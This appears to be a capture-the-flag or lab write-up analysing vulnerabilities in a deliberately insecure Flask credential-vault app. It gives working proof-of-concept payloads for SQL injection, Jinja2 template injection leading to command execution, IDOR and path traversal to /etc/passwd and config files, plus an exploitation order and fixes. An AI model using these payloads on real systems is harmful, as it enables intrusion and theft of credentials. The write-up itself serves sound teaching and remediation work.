# Vaultkeeper — Vulnerability Analysis

Flask 3.0.3 / Werkzeug 3.0.3 credential-vault app. SQLite backend, session-based auth.

## Accounts (seeded)
| User | Pass | Role |
|---|---|---|
| analyst | vaultkeeper | user (owner_id 2) |
| admin | R3dT34m-w0nt-cr4ck-th1s-2026 | admin (owner_id 1) |

## Findings

### 1. SQL Injection — `/search` (High)
```python
cursor.execute(
    f"SELECT title, secret FROM vault WHERE owner_id = {uid} AND title LIKE '%{q}%'"
)
```
`q` is spliced directly into the query. Classic UNION-based SQLi via the `title LIKE` clause. `owner_id` is server-controlled (from session), so injection is scoped to the `%{q}%` segment — break out with `%' UNION SELECT ...--`.
- PoC: `?q=' UNION SELECT flag, flag FROM system_flags--` → dumps FLAG1.
- Errors are caught and returned as `error = str(exc)` on the page → useful for blind/error-based enumeration of schema.

### 2. SSTI — `/search` heading (Critical)
```python
heading = render_template_string("Results for: " + q) if q else ""
```
User input concatenated into a template string then rendered — textbook Jinja2 SSTI.
- PoC: `?q={{7*7}}` → heading shows `49`.
- RCE path: `?q={{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}`

### 3. IDOR — `/vault/<int:item_id>` (High)
```python
row = db.execute(
    "SELECT id, title, secret, owner_id FROM vault WHERE id = ?", (item_id,)
).fetchone()
```
No check that `row["owner_id"] == session["user_id"]`. Any authenticated user can enumerate `item_id` 1–4 and read admin's vault entries (Production DB creds, Backup Server creds) directly.

### 4. Path Traversal — `/files/download` (High)
```python
filename = request.args.get("file", "")
path = os.path.join(UPLOAD_DIR, filename)
```
No sanitization of `filename`. `os.path.join` will happily honor `../` sequences or an absolute path.
- PoC: `?file=../app.py`, `?file=../config.py` (likely holds `SECRET_KEY`), or `?file=/etc/passwd`.

### 5. Session secret exposure risk
`config.py` was opened/edited (`nano config.py`) but not printed to output here — worth confirming `SECRET_KEY` isn't a weak/default value, since combined with path traversal (#4) it may be directly readable, enabling session forgery.

## Exploitation order (suggested)
1. Path traversal → read `config.py` for `SECRET_KEY` + confirm `DEBUG` flag.
2. IDOR on `/vault/1`–`/vault/4` → grab admin creds without needing SQLi.
3. SQLi or SSTI on `/search` → pull `FLAG1` from `system_flags`.

## Root cause summary
All four bugs stem from the same pattern: user input reaches a sink (SQL string, template string, filesystem path, or record lookup) without parameterization, sandboxing, sanitization, or an ownership check.

## Fix recommendations
- SQLi: parameterized queries (`?` placeholders for `title LIKE`) with `owner_id` still server-set.
- SSTI: never pass user input into `render_template_string`; use `render_template` with the value as a context variable.
- IDOR: add `AND owner_id = ?` to the vault_item query, or check `row["owner_id"] != session["user_id"]` → `abort(403)`.
- Path traversal: `werkzeug.utils.secure_filename(filename)` + verify resolved path stays under `UPLOAD_DIR` (`os.path.realpath` check).

